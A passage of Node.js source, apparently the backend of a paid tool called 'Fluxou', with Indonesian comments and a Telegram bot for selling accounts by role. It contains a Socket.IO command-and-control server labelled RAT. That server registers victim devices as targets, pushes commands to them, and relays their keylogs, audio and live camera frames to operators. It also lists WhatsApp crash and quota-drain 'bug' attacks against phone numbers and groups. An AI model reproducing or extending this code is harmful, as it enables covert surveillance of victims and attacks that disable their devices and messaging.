// ═══════════════════════════════════════════════════════════════════════
// 🔥 FLUXOU BACKEND — V6 (CLEAN EDITION + TEAM PROJECT SYSTEM + TRIAL)
// PORT 4607 | Fitur Telegram, Pakasir, RAT, VPS, Team Project, Trial, dll
// ═══════════════════════════════════════════════════════════════════════

const SETTINGS = require('./config/settings');

const {
  PORT,
  WS_PORT,
  HOST,
  SERVER_URL,
  PAKASIR,
  TELEGRAM
} = SETTINGS;

// ─── CONFIG TELEGRAM ─────────────────────────────────
const TelegramBot = require("node-telegram-bot-api");
const TG_TOKEN = TELEGRAM.TOKEN;
const MAIN_DEV_ID = TELEGRAM.MAIN_DEV_ID;
const NOTIFCREATE_GROUPS = TELEGRAM.NOTIFCREATE_GROUPS;

const bot = new TelegramBot(TG_TOKEN, { polling: true });

// ─── CONFIG TRIAL ─────────────────
const TRIAL_LOG_ID = "1325618223";
const CHANNELS_TO_JOIN = [
  { name: "CHANEL", id: "@wahyustorr" },
  { name: "GROUP", id: "fluxoustor" }
];
const pendingTrial = new Map();

bot.on('polling_error', (err) => {
  console.log('[TG POLLING ERROR]', err.message);
});

async function sendNotifCreate(text) {
  for (const groupId of NOTIFCREATE_GROUPS) {
    try { await bot.sendMessage(groupId, text, { parse_mode: "Markdown" }); } catch (err) {}
  }
}

// ─── PORT ────────────────────────────────────────────
const wsPort = WS_PORT;

// ─── PAKASIR ─────────────────────────────────────────
const PAKASIR_PROJECT = PAKASIR.PROJECT;
const PAKASIR_API_KEY = PAKASIR.API_KEY;
const PAKASIR_BASE_URL = PAKASIR.BASE_URL;
const PAKASIR_EXPIRE_MINUTES = PAKASIR.EXPIRE_MINUTES;
const PAKASIR_CHECK_INTERVAL = PAKASIR.CHECK_INTERVAL;

// ─────────────────────────────────────────────────────────────
// 1. STDOUT / STDERR FILTER
// ─────────────────────────────────────────────────────────────
const originalStdoutWrite = process.stdout.write.bind(process.stdout);
const originalStderrWrite = process.stderr.write.bind(process.stderr);

process.on('unhandledRejection', (reason, promise) => {
  console.log('Unhandled Rejection:', reason);
});

process.on('uncaughtException', (err) => {
  console.log('Uncaught Exception:', err);
});

process.stdout.write = (chunk, encoding, callback) => {
  if (typeof chunk === 'string' && (
    chunk.includes('Closing stale open session') ||
    chunk.includes('Closing session') ||
    chunk.includes('Failed to decrypt message') ||
    chunk.includes('Session error') ||
    chunk.includes('Closing open session') ||
    chunk.includes('Removing old closed'))
  ) return true;
  return originalStdoutWrite(chunk, encoding, callback);
};

process.stderr.write = (chunk, encoding, callback) => {
  if (typeof chunk === 'string' && (
    chunk.includes('Closing stale open session') ||
    chunk.includes('Closing session:') ||
    chunk.includes('Failed to decrypt message') ||
    chunk.includes('Session error:') ||
    chunk.includes('Closing open session') ||
    chunk.includes('Removing old closed'))
  ) return true;
  return originalStderrWrite(chunk, encoding, callback);
};

const safeExit = process.exit;

// ─────────────────────────────────────────────────────────────
// 2. IMPORTS
// ─────────────────────────────────────────────────────────────
const {
    default: makeWASocket,
    useMultiFileAuthState,
    downloadContentFromMessage,
    emitGroupParticipantsUpdate,
    emitGroupUpdate,
    generateWAMessageContent,
    generateWAMessage,
    makeInMemoryStore,
    prepareWAMessageMedia,
    generateWAMessageFromContent,
    MediaType,
    areJidsSameUser,
    WAMessageStatus,
    downloadAndSaveMediaMessage,
    AuthenticationState,
    GroupMetadata,
    initInMemoryKeyStore,
    getContentType,
    MiscMessageGenerationOptions,
    useSingleFileAuthState,
    BufferJSON,
    WAMessageProto,
    MessageOptions,
    WAFlag,
    WANode,
    WAMetric,
    ChatModification,
    MessageTypeProto,
    WALocationMessage,
    ReconnectMode,
    WAContextInfo,
    proto,
    WAGroupMetadata,
    ProxyAgent,
    waChatKey,
    MimetypeMap,
    MediaPathMap,
    WAContactMessage,
    WAContactsArrayMessage,
    WAGroupInviteMessage,
    WATextMessage,
    WAMessageContent,
    WAMessage,
    BaileysError,
    WA_MESSAGE_STATUS_TYPE,
    MediaConnInfo,
    URL_REGEX,
    WAUrlInfo,
    WA_DEFAULT_EPHEMERAL,
    WAMediaUpload,
    jidDecode,
    mentionedJid,
    processTime,
    Browser,
    MessageType,
    makeChatsSocket,
    generateProfilePicture,
    Presence,
    WA_MESSAGE_STUB_TYPES,
    Mimetype,
    relayWAMessage,
    Browsers,
    GroupSettingChange,
    DisconnectReason,
    WASocket,
    encodeWAMessage,
    getStream,
    WAProto,
    isBaileys,
    AnyMessageContent,
    fetchLatestWaWebVersion,
    templateMessage,
    fetchLatestBaileysVersion,
    InteractiveMessage,
    Header,
    viewOnceMessage,
    groupStatusMentionMessage,
} = require('@denzz221/baileys');

const express = require("express");
const readline = require("readline");
const crypto = require("crypto");
const app = express();
const fs = require("fs");
const fsPromises = require('fs').promises;
const path = require('path');
const helmet = require('helmet');
const cors = require('cors');
const socketIo = require('socket.io');
const pino = require('pino');
const P = require('pino');
const axios = require('axios');
const vm = require('vm');
const os = require('os');
const http = require('http');
const multer = require('multer');
const https = require('https');
const server = http.createServer(app);
const { Client } = require('ssh2');

// ─────────────────────────────────────────────────────────────
// 3. EXPRESS SETUP
// ─────────────────────────────────────────────────────────────
app.use(helmet());
app.use(cors());
app.use(express.urlencoded({ extended: false }));
app.use(express.json({ limit: '500mb' }));

const io = socketIo(server, {
    cors: { origin: "*" },
    maxHttpBufferSize: 1e8
});

const uploadDir = path.join(__dirname, 'uploads', 'profiles');
if (!fs.existsSync(uploadDir)) {
  fs.mkdirSync(uploadDir, { recursive: true });
}

const storage = multer.diskStorage({
  destination: (req, file, cb) => {
    cb(null, uploadDir);
  },
  filename: (req, file, cb) => {
    const ext = path.extname(file.originalname);
    const name = path.basename(file.originalname, ext);
    cb(null, `${name}-${Date.now()}${ext}`);
  },
});

const upload = multer({
  storage: storage,
  limits: { fileSize: 5 * 1024 * 1024 },
  fileFilter: (req, file, cb) => {
    const allowedMimes = ['image/jpeg', 'image/png', 'image/gif', 'image/webp'];
    if (allowedMimes.includes(file.mimetype)) {
      cb(null, true);
    } else {
      cb(new Error('Only image files are allowed'));
    }
  },
});

// ─────────────────────────────────────────────────────────────
// 4. GLOBAL STATE & FOLDERS
// ─────────────────────────────────────────────────────────────
let activeConnections = {};
const biz = {};
const mess = {};

const THEME_SETTINGS_PATH = path.join(__dirname, 'theme_settings.json');
const THEME_IMAGES_PATH = path.join(__dirname, 'theme_images');

if (!fs.existsSync(THEME_IMAGES_PATH)) fs.mkdirSync(THEME_IMAGES_PATH, { recursive: true });
if (!fs.existsSync(THEME_SETTINGS_PATH)) fs.writeFileSync(THEME_SETTINGS_PATH, JSON.stringify({}));

const onlineUsers = new Map();

function loadThemeSettings() {
  try {
    if (!fs.existsSync(THEME_SETTINGS_PATH)) {
      fs.writeFileSync(THEME_SETTINGS_PATH, JSON.stringify({}));
      return {};
    }
    return JSON.parse(fs.readFileSync(THEME_SETTINGS_PATH, 'utf8'));
  } catch (err) {
    return {};
  }
}

function saveThemeSettings(data) {
  try {
    fs.writeFileSync(THEME_SETTINGS_PATH, JSON.stringify(data, null, 2));
  } catch (err) {}
}

// ─────────────────────────────────────────────────────────────
// 5. TEAM PROJECT SYSTEM
// ─────────────────────────────────────────────────────────────
const TEAM_FILE = path.join(__dirname, 'team_list.json');

function loadTeam() {
  try {
    if (!fs.existsSync(TEAM_FILE)) fs.writeFileSync(TEAM_FILE, JSON.stringify([]));
    return JSON.parse(fs.readFileSync(TEAM_FILE, 'utf8'));
  } catch { return []; }
}

function saveTeam(list) {
  try { fs.writeFileSync(TEAM_FILE, JSON.stringify(list, null, 2)); } catch {}
}

function isTeam(userId) {
  const team = loadTeam();
  return team.some(t => t.id === userId.toString());
}

function canCreateAccount(userId) {
  return userId.toString() === MAIN_DEV_ID || isTeam(userId);
}

function canCreateRole(userId, role) {
  if (userId.toString() === MAIN_DEV_ID) return true;
  const team = loadTeam();
  const member = team.find(t => t.id === userId.toString());
  if (!member) return false;
  if (!member.roles || member.roles.length === 0) return false;
  return member.roles.includes(role);
}

// ─── STATE untuk FLOW CUSTOM AKUN ───
const pendingCustomAkun = new Map();

// ─────────────────────────────────────────────────────────────
// 6. DATABASE / KEY / SESSION
// ─────────────────────────────────────────────────────────────
const DB_PATH = "./database.json";
const SESSION_PATH = path.join(__dirname, "permenmd");
const THIRTY_MINUTES = 30 * 60 * 1000;
const KEY_FILE = path.join(__dirname, 'keyList.json');
const ACTIVE_KEYS_FILE = path.join(__dirname, 'active_keys.json');

function loadActiveKeys() {
  try {
    if (fs.existsSync(ACTIVE_KEYS_FILE)) {
      return JSON.parse(fs.readFileSync(ACTIVE_KEYS_FILE, 'utf8'));
    }
  } catch (e) {}
  return {};
}

function saveActiveKeys() {
  try {
    fs.writeFileSync(ACTIVE_KEYS_FILE, JSON.stringify(activeKeys, null, 2));
  } catch (e) {}
}

let activeKeys = loadActiveKeys();

// ─────────────────────────────────────────────────────────────
// 7. BUG LIST
// ─────────────────────────────────────────────────────────────
const BugNomor = [
  { bug_id: 'delayhard',      bug_name: "DELAY ONE HIT",       mode: 'nomor' },
  { bug_id: 'kekalahantelak', bug_name: "BANTAI MASALALUNYA",     mode: 'nomor' },
  { bug_id: 'buldozerhard',       bug_name: "SEDOT KUOTA",         mode: 'nomor' },
  { bug_id: 'freezenewnih',   bug_name: "FC LOW ANDRO",        mode: 'nomor' },
  { bug_id: "buglowandro",       bug_name: "BUG ANDRO 10-13",     mode: 'nomor' },
  { bug_id: 'hardnewss',        bug_name: "MODE BANTAI",         mode: 'nomor' },
];

const BugGroup = [
  { bug_id: "ban_nido",     bug_name: "BANINDO",         mode: 'group' },
  { bug_id: "fc_groups",     bug_name: "FORCLOSE GROUP",         mode: 'group' },
];

const bugs = [...BugNomor, ...BugGroup];

// ─────────────────────────────────────────────────────────────
// 8. GLOBAL STATE
// ─────────────────────────────────────────────────────────────
if (!global.orders) global.orders = new Map();

const news = [
  {
    image: "https://ganga--link--ghhzdp9sv8hk.code.run/i/ala4mj1y3u",
    title: "Fluxou Prime",
    desc: "Developed By @wahyuxfluxou"
  }
];

let cncActive = true;
let vpsList = [];
let vpsConnections = {};
const VPS_FILE = 'vps.json';

let sikmanuk = [];
try {
  if (fs.existsSync("keyList.json")) {
    sikmanuk = JSON.parse(fs.readFileSync("keyList.json", "utf8"));
  }
} catch (e) {
  console.log("[WARN] Gagal load keyList.json:", e.message);
}

fs.watchFile("keyList.json", () => {
  try {
    console.log("[📂] keyList.json changed, reloading...");
    sikmanuk = JSON.parse(fs.readFileSync("keyList.json", "utf8"));
  } catch (e) {
    console.log("[WARN] Gagal reload keyList.json:", e.message);
  }
});

// ─────────────────────────────────────────────────────────────
// 9. PAKASIR FUNCTIONS
// ─────────────────────────────────────────────────────────────
async function pakasirCreateQris(orderId, amount) {
  try {
    const res = await axios.post(`${PAKASIR_BASE_URL}/transactioncreate/qris`, {
      project: PAKASIR_PROJECT,
      order_id: orderId,
      amount: amount,
      api_key: PAKASIR_API_KEY
    }, { timeout: 15000 });
    return res.data?.payment;
  } catch (err) {
    console.error("[PAKASIR] Gagal create QRIS:", err.response?.data || err.message);
    return null;
  }
}

async function pakasirCheckStatus(orderId, amount) {
    try {
        const res = await axios.get(`${PAKASIR_BASE_URL}/transactiondetail`, {
            params: {
                project: PAKASIR_PROJECT,
                amount: amount,
                order_id: orderId,
                api_key: PAKASIR_API_KEY
            },
            timeout: 15000
        });
        return res.data?.transaction;
    } catch (err) {
        return null;
    }
}

async function pakasirCancel(orderId, amount) {
  try {
    await axios.post(`${PAKASIR_BASE_URL}/transactioncancel`, {
      project: PAKASIR_PROJECT,
      order_id: orderId,
      amount: amount,
      api_key: PAKASIR_API_KEY
    }, { timeout: 15000 });
  } catch (err) {
    console.error("[PAKASIR] Gagal cancel:", err.message);
  }
}

function clearOrderTimers(order) {
  if (!order) return;
  if (order.pollTimer) clearInterval(order.pollTimer);
  if (order.expireTimer) clearTimeout(order.expireTimer);
  order.pollTimer = null;
  order.expireTimer = null;
}

// ─────────────────────────────────────────────────────────────
// 10. LOG HELPERS
// ─────────────────────────────────────────────────────────────
async function appendLogAsync(filePath, data) {
  try {
    if (fs.existsSync(filePath)) {
      const stats = fs.statSync(filePath);
      if (stats.size > 5 * 1024 * 1024) {
        fs.writeFileSync(filePath, '');
      }
    }
    await fsPromises.appendFile(filePath, data);
  } catch (err) {}
}

async function autoRefresh() {
  try {
    if (!fs.existsSync(SESSION_PATH)) {
      console.log("⚠️ Folder 'permenmd' tidak ditemukan.");
    } else {
      let deletedCount = 0;
      const userFolders = fs.readdirSync(SESSION_PATH);

      for (const userFolder of userFolders) {
        const userPath = path.join(SESSION_PATH, userFolder);
        if (!fs.lstatSync(userPath).isDirectory()) continue;

        const hasJson = fs.readdirSync(userPath).some(f => f.endsWith(".json"));
        if (!hasJson) {
          fs.rmSync(userPath, { recursive: true, force: true });
          deletedCount++;
        }
      }
      console.log(`[AUTO REFRESH] ${deletedCount} folder session kosong dihapus.`);
    }
  } catch (err) {}
}

const LOGS_DIR = path.join(__dirname, 'user_logs');
if (!fs.existsSync(LOGS_DIR)) fs.mkdirSync(LOGS_DIR, { recursive: true });

function hapusIsiUserLogs() {
  if (!fs.existsSync(LOGS_DIR)) return;
  const files = fs.readdirSync(LOGS_DIR);
  for (const file of files) {
    fs.rmSync(path.join(LOGS_DIR, file), { recursive: true, force: true });
  }
}

function saveUserLog(username, type, title, description) {
  try {
    const userLogPath = path.join(LOGS_DIR, `${username}.json`);
    let logs = fs.existsSync(userLogPath) ? JSON.parse(fs.readFileSync(userLogPath, 'utf8')) : [];
    logs.push({ type, title, description, timestamp: Date.now() });
    if (logs.length > 100) logs = logs.slice(-100);
    fs.writeFileSync(userLogPath, JSON.stringify(logs, null, 2));
  } catch (err) {}
}

// ─────────────────────────────────────────────────────────────
// 11. ROLE HIERARCHY
// ─────────────────────────────────────────────────────────────
const ROLE_HIERARCHY = {
  developer: 10, teamproject: 9, ceo: 8, highowner: 7,
  owner: 6, admin: 5, partner: 4, moderator: 3,
  vip: 2, reseller: 1.5, member: 1,
};

const ROLE_CAN_CREATE = {
  developer: ['developer', 'teamproject', 'ceo', 'highowner', 'owner', 'admin', 'partner', 'moderator', 'vip', 'reseller', 'member'],
  teamproject: ['ceo', 'highowner', 'owner', 'admin', 'partner', 'moderator', 'vip', 'reseller', 'member'],
  ceo: ['highowner', 'owner', 'admin', 'partner', 'moderator', 'vip', 'reseller', 'member'],
  highowner: ['owner', 'admin', 'partner', 'moderator', 'vip', 'reseller', 'member'],
  owner: ['admin', 'partner', 'moderator', 'vip', 'reseller', 'member'],
  admin: ['partner', 'moderator', 'vip', 'reseller', 'member'],
  partner: ['moderator', 'vip', 'reseller', 'member'],
  moderator: ['vip', 'reseller', 'member'],
  vip: ['vip', 'reseller', 'member'],
  reseller: ['member'],
  member: [],
};

const ROLE_CAN_VIEW = {
  developer: ['developer', 'teamproject', 'ceo', 'highowner', 'owner', 'admin', 'partner', 'moderator', 'vip', 'reseller', 'member'],
  teamproject: ['ceo', 'highowner', 'owner', 'admin', 'partner', 'moderator', 'vip', 'reseller', 'member'],
  ceo: ['highowner', 'owner', 'admin', 'partner', 'moderator', 'vip', 'reseller', 'member'],
  highowner: ['owner', 'admin', 'partner', 'moderator', 'vip', 'reseller', 'member'],
  owner: ['admin', 'partner', 'moderator', 'vip', 'reseller', 'member'],
  admin: ['partner', 'moderator', 'vip', 'reseller', 'member'],
  partner: ['moderator', 'vip', 'reseller', 'member'],
  moderator: ['vip', 'reseller', 'member'],
  vip: ['vip', 'reseller', 'member'],
  reseller: ['member'],
  member: ['member'],
};

const ROLE_CAN_DELETE = {
  developer: ['developer', 'teamproject', 'ceo', 'highowner', 'owner', 'admin', 'partner', 'moderator', 'vip', 'reseller', 'member'],
  teamproject: ['ceo', 'highowner', 'owner', 'admin', 'partner', 'moderator', 'vip', 'reseller', 'member'],
  ceo: ['highowner', 'owner', 'admin', 'partner', 'moderator', 'vip', 'reseller', 'member'],
  highowner: ['owner', 'admin', 'partner', 'moderator', 'vip', 'reseller', 'member'],
  owner: ['admin', 'partner', 'moderator', 'vip', 'reseller', 'member'],
  admin: ['partner', 'moderator', 'vip', 'reseller', 'member'],
  partner: ['moderator', 'vip', 'reseller', 'member'],
  moderator: ['vip', 'reseller', 'member'],
  vip: ['vip', 'reseller', 'member'],
  reseller: ['member'],
  member: [],
};

const ROLE_CAN_EDIT = {
  developer: ['developer', 'teamproject', 'ceo', 'highowner', 'owner', 'admin', 'partner', 'moderator', 'vip', 'reseller', 'member'],
  teamproject: ['ceo', 'highowner', 'owner', 'admin', 'partner', 'moderator', 'vip', 'reseller', 'member'],
  ceo: ['highowner', 'owner', 'admin', 'partner', 'moderator', 'vip', 'reseller', 'member'],
  highowner: ['owner', 'admin', 'partner', 'moderator', 'vip', 'reseller', 'member'],
  owner: ['admin', 'partner', 'moderator', 'vip', 'reseller', 'member'],
  admin: ['partner', 'moderator', 'vip', 'reseller', 'member'],
  partner: ['moderator', 'vip', 'reseller', 'member'],
  moderator: ['vip', 'reseller', 'member'],
  vip: ['vip', 'reseller', 'member'],
  reseller: ['member'],
  member: [],
};

const ROLE_MAX_DURATION = {
  developer: 9999, teamproject: 9999, ceo: 9999, highowner: 9999,
  owner: 9999, admin: 9999, partner: 9999, moderator: 9999,
  vip: 9999, reseller: 9999, member: 9999,
};

// ─────────────────────────────────────────────────────────────
// 12. DB REMOTE
// ─────────────────────────────────────────────────────────────
const DB_DIR = './data';
if (!fs.existsSync(DB_DIR)) fs.mkdirSync(DB_DIR);

const FILES = {
    TARGETS: path.join(DB_DIR, 'targets.json'),
    NOTIFS: path.join(DB_DIR, 'notifications.json'),
    COMMANDS: path.join(DB_DIR, 'commands.json'),
    RESPONSES: path.join(DB_DIR, 'responses.json'),
    UIDS: path.join(DB_DIR, 'uids.json')
};

const readDB = (file) => {
    if (!fs.existsSync(file)) return [];
    try { return JSON.parse(fs.readFileSync(file, 'utf8') || '[]'); } catch (e) { return []; }
};

const saveDatabaseX = (file, data) => {
    try { fs.writeFileSync(file, JSON.stringify(data, null, 2)); } catch (e) {}
};

function generateUID() {
    const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789';
    let uid = '';
    for (let i = 0; i < 16; i++) uid += chars[Math.floor(Math.random() * chars.length)];
    return uid;
}

function genPairId() {
    const chars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789';
    let pairId = '';
    for (let i = 0; i < 8; i++) {
        pairId += chars.charAt(Math.floor(Math.random() * chars.length));
    }
    return pairId;
}

// ─────────────────────────────────────────────────────────────
// 13. SOCKET.IO — RAT + ONLINE COUNT (TANPA CS)
// ─────────────────────────────────────────────────────────────
io.on('connection', (socket) => {
    const { id, type, uid } = socket.handshake.query;

    if (uid) socket.join(uid);
    if (id) socket.join(id);

    if (type === 'admin') {
        socket.join('ADMIN_ROOM');
        const targets = readDB(FILES.TARGETS);
        const operatorUid = socket.handshake.query.operatorUid;
        let filteredTargets = targets;
        if (operatorUid) filteredTargets = targets.filter(t => t.uid === operatorUid || t.admin === socket.handshake.query.username);
        socket.emit('targets_list', { count: filteredTargets.length, targets: filteredTargets });
    }

    socket.on('join_bug_progress', (data) => { if (data?.requestId) socket.join(`bug_progress_${data.requestId}`); });
    socket.on('leave_bug_progress', (data) => { if (data?.requestId) socket.leave(`bug_progress_${data.requestId}`); });
    socket.on('subscribe_online', () => { socket.join('online_stats'); socket.emit('online_count', { count: getOnlineUserCount(), timestamp: Date.now() }); });
    socket.on('unsubscribe_online', () => { socket.leave('online_stats'); });

    socket.on('register_target', (data) => {
        const { deviceId, uid, model, battery, admin } = data;
        if (!deviceId || !uid) return;
        const uids = readDB(FILES.UIDS);
        const validUid = uids.find(u => u.uid === uid);
        if (!validUid) return;

        let targets = readDB(FILES.TARGETS);
        let index = targets.findIndex(t => t.uid === uid || t.id === deviceId);

        const entry = { id: deviceId, uid, admin: admin || validUid.username, model: model || 'Unknown', status: 'Online', battery: battery || '100', lastSeen: new Date().toISOString() };
        if (index !== -1) targets[index] = { ...targets[index], ...entry };
        else targets.push({ ...entry, registeredAt: new Date().toISOString() });

        saveDatabaseX(FILES.TARGETS, targets);
        io.to('ADMIN_ROOM').emit('device_registered', { deviceId, uid, status: 'Online', timestamp: Date.now() });
    });

    socket.on('send_command', (data) => {
        const { uid, deviceId, cmd, extra } = data;
        const targetRoom = uid || deviceId;
        if (targetRoom && cmd) {
            io.to(targetRoom).emit('receive_command', { command: cmd, extra: extra || '' });
            io.to(targetRoom).emit('new_command', { command: cmd, extra: extra || '' });
        }
    });

    socket.on('heartbeat', (data) => {
        const { uid, deviceId, status, battery } = data;
        let targets = readDB(FILES.TARGETS);
        let target = targets.find(t => t.uid === uid || t.id === deviceId);
        if (target) {
            target.status = status || 'Online';
            target.lastSeen = new Date().toISOString();
            if (battery) target.battery = battery;
            saveDatabaseX(FILES.TARGETS, targets);
            io.to('ADMIN_ROOM').emit('heartbeat_update', { uid, deviceId, status: target.status, battery: target.battery, lastSeen: target.lastSeen });
        }
    });

    socket.on('target_response', (data) => {
        io.to('ADMIN_ROOM').emit('target_response', data);
        if (data.cmd === 'live_camera_frame') io.to('ADMIN_ROOM').emit('live_frame', { id: data.deviceId, image: data.data?.image });
    });

    socket.on('keylog_data', (data) => io.to('ADMIN_ROOM').emit('keylog_data', data));
    socket.on('audio_chunk', (data) => io.to('ADMIN_ROOM').emit('audio_chunk', data));

    socket.on('disconnect', () => {
        const { id, uid } = socket.handshake.query;
        if (id || uid) {
            let targets = readDB(FILES.TARGETS);
            let target = targets.find(t => t.uid === uid || t.id === id);
            if (target) {
                target.status = 'Offline';
                target.lastSeen = new Date().toISOString();
                saveDatabaseX(FILES.TARGETS, targets);
                io.to('ADMIN_ROOM').emit('target_status', { uid: target.uid, id: target.id, status: 'Offline' });
            }
        }
    });
});

function getOnlineUserCount() {
  let count = 0;
  const now = Date.now();
  for (const [username, data] of onlineUsers) { if (now - data.lastPing <= 30000) count++; }
  return count;
}

// ─────────────────────────────────────────────────────────────
// 14. BOT TELEGRAM COMMANDS
// ─────────────────────────────────────────────────────────────
bot.onText(/^\/start/, (msg) => {
  const chatId = msg.chat.id;
  const id = msg.from.id.toString();
  const name = msg.from.first_name || "User";

  let text = `👋 Halo *${name}*!\n\n`;
  text += `Selamat datang di *Fluxou Bot Management*.\n`;
  text += `Bot ini digunakan untuk memanajemen server dan akun APK lu.\n\n`;

  text += `📌 *Command Tersedia:*\n`;
  if (id === MAIN_DEV_ID) {
    text += `• /customakun — Buat akun baru\n`;
    text += `• /addteam — Daftarkan Team Project\n`;
    text += `• /removeteam — Hapus Team Project\n`;
    text += `• /listteam — Lihat daftar Team Project\n`;
    text += `• /setroles — Atur role Team Project\n`;
    text += `• /clear — Bersihkan folder session\n`;
  } else if (isTeam(id)) {
    text += `• /customakun — Buat akun baru\n`;
    text += `_(Kamu terdaftar sebagai Team Project)_\n`;
  } else {
    text += `• /gettrial — Klaim akun Trial 1 Hari\n`;
    text += `_(Kamu tidak memiliki akses command khusus)_\n`;
  }

  bot.sendMessage(chatId, text, {
    parse_mode: "Markdown",
    reply_markup: {
      inline_keyboard: [
        [
          { text: "📢 CHANNEL", url: "https://t.me/wahyustorr" },
          { text: "👑 OWNER", url: "https://t.me/wahyuxfluxou" },
        ],
      ],
    },
  });
});

bot.onText(/^\/clear/, async (msg) => {
  const chatId = msg.chat.id;
  const id = msg.from.id.toString();

  if (id !== MAIN_DEV_ID) {
    return bot.sendMessage(chatId, "❌ *AKSES DITOLAK!*\nHanya Main Dev yang bisa menggunakan command ini.", { parse_mode: "Markdown" });
  }

  const statusMsg = await bot.sendMessage(chatId, "⏳ Sedang membersihkan folder `vip` dan `permenmd`...", { parse_mode: "Markdown" });

  try {
    const vipPath = path.join(__dirname, 'vip');
    const permenmdPath = path.join(__dirname, 'permenmd');
    let deletedCount = 0;

    if (fs.existsSync(vipPath)) {
      for (const file of fs.readdirSync(vipPath)) {
        fs.rmSync(path.join(vipPath, file), { recursive: true, force: true });
        deletedCount++;
      }
    }

    if (fs.existsSync(permenmdPath)) {
      for (const file of fs.readdirSync(permenmdPath)) {
        fs.rmSync(path.join(permenmdPath, file), { recursive: true, force: true });
        deletedCount++;
      }
    }

    bot.editMessageText(`✅ *BERHASIL DIBERSIHKAN!*\n\n🗑️ Total item dihapus: *${deletedCount}*`, { chat_id: chatId, message_id: statusMsg.message_id, parse_mode: "Markdown" });
  } catch (err) {
    bot.editMessageText(`❌ *GAGAL:*\n\`${err.message}\``, { chat_id: chatId, message_id: statusMsg.message_id, parse_mode: "Markdown" });
  }
});

// ─── TEAM PROJECT COMMANDS ───
bot.onText(/^\/addteam(?:\s+(.+))?/, (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id.toString();

  if (senderId !== MAIN_DEV_ID) {
    return bot.sendMessage(chatId, "❌ *AKSES DITOLAK!*\nHanya Main Dev yang bisa menambah Team.", { parse_mode: "Markdown" });
  }

  const target = match[1];
  if (!target && !msg.reply_to_message) {
    return bot.sendMessage(chatId,
      "⚠️ *FORMAT SALAH!*\n\nGunakan:\n`/addteam <id_telegram>`\n\nAtau reply pesan orang dengan command `/addteam`",
      { parse_mode: "Markdown" });
  }

  let targetId, targetName;
  if (msg.reply_to_message) {
    targetId = msg.reply_to_message.from.id.toString();
    targetName = msg.reply_to_message.from.first_name;
  } else {
    targetId = target.replace('@', '');
    targetName = target;
  }

  const team = loadTeam();
  if (team.some(t => t.id === targetId)) {
    return bot.sendMessage(chatId, `✅ *${targetName}* sudah menjadi Team Project.`, { parse_mode: "Markdown" });
  }

  team.push({
    id: targetId,
    username: targetName,
    roles: ["developer", "teamproject"],
    addedAt: new Date().toISOString(),
    addedBy: senderId,
  });
  saveTeam(team);

  bot.sendMessage(chatId,
    `✅ *BERHASIL MENAMBAHKAN TEAM!*\n\n` +
    `👤 Nama: *${targetName}*\n` +
    `🆔 ID: \`${targetId}\`\n` +
    `🛡️ Role yang bisa dibuat: *Developer, Team Project*\n\n` +
    `Gunakan \`/setroles ${targetId} role1,role2\` untuk ubah role.`,
    { parse_mode: "Markdown" });
});

bot.onText(/^\/removeteam(?:\s+(.+))?/, (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id.toString();

  if (senderId !== MAIN_DEV_ID) {
    return bot.sendMessage(chatId, "❌ *AKSES DITOLAK!*", { parse_mode: "Markdown" });
  }

  const target = match[1];
  if (!target) {
    return bot.sendMessage(chatId, "⚠️ Format: `/removeteam <id_telegram>`", { parse_mode: "Markdown" });
  }

  let team = loadTeam();
  const before = team.length;
  const targetId = target.replace('@', '');
  team = team.filter(t => t.id !== targetId);
  saveTeam(team);

  if (team.length === before) {
    return bot.sendMessage(chatId, `❌ ID \`${targetId}\` tidak ditemukan.`, { parse_mode: "Markdown" });
  }

  bot.sendMessage(chatId, `✅ Berhasil menghapus Team Project \`${targetId}\`.`, { parse_mode: "Markdown" });
});

bot.onText(/^\/listteam/, (msg) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id.toString();

  if (senderId !== MAIN_DEV_ID) {
    return bot.sendMessage(chatId, "❌ *AKSES DITOLAK!*", { parse_mode: "Markdown" });
  }

  const team = loadTeam();
  if (team.length === 0) {
    return bot.sendMessage(chatId, "📭 Belum ada Team Project terdaftar.", { parse_mode: "Markdown" });
  }

  let text = `👥 *DAFTAR TEAM PROJECT (${team.length})*\n\n`;
  team.forEach((t, i) => {
    text += `${i + 1}. *${t.username}*\n`;
    text += `   ID: \`${t.id}\`\n`;
    text += `   Roles: ${t.roles.join(', ')}\n\n`;
  });

  bot.sendMessage(chatId, text, { parse_mode: "Markdown" });
});

bot.onText(/^\/setroles\s+(\S+)\s+(.+)/, (msg, match) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id.toString();

  if (senderId !== MAIN_DEV_ID) {
    return bot.sendMessage(chatId, "❌ *AKSES DITOLAK!*", { parse_mode: "Markdown" });
  }

  const targetId = match[1].replace('@', '');
  const roles = match[2].split(',').map(r => r.trim().toLowerCase());

  const team = loadTeam();
  const member = team.find(t => t.id === targetId);
  if (!member) {
    return bot.sendMessage(chatId, `❌ ID \`${targetId}\` tidak ditemukan.`, { parse_mode: "Markdown" });
  }

  member.roles = roles;
  saveTeam(team);

  bot.sendMessage(chatId,
    `✅ Role untuk *${member.username}* berhasil diubah.\n\n` +
    `🛡️ Role: *${roles.join(', ')}*`,
    { parse_mode: "Markdown" });
});

// ─── CUSTOM AKUN FLOW ───
bot.onText(/^\/customakun$/, async (msg) => {
  const chatId = msg.chat.id;
  const senderId = msg.from.id.toString();

  if (!canCreateAccount(senderId)) {
    return bot.sendMessage(chatId,
      "❌ *AKSES DITOLAK!*\nHanya Main Dev dan Team Project yang bisa membuat akun.",
      { parse_mode: "Markdown" });
  }

  const roleButtons = [
    [
      { text: "👑 Developer", callback_data: "ca_role_developer" },
      { text: "👥 Team Project", callback_data: "ca_role_teamproject" },
    ],
    [
      { text: "💼 CEO", callback_data: "ca_role_ceo" },
      { text: "💎 High Owner", callback_data: "ca_role_highowner" },
    ],
    [
      { text: "🔑 Owner", callback_data: "ca_role_owner" },
      { text: "🛡️ Admin", callback_data: "ca_role_admin" },
    ],
    [
      { text: "🤝 Partner", callback_data: "ca_role_partner" },
      { text: "⚖️ Moderator", callback_data: "ca_role_moderator" },
    ],
    [
      { text: "⭐ VIP", callback_data: "ca_role_vip" },
      { text: "🏪 Reseller", callback_data: "ca_role_reseller" },
    ],
    [
      { text: "👤 Member", callback_data: "ca_role_member" },
    ],
    [
      { text: "❌ Batal", callback_data: "ca_cancel" },
    ],
  ];

  bot.sendMessage(chatId,
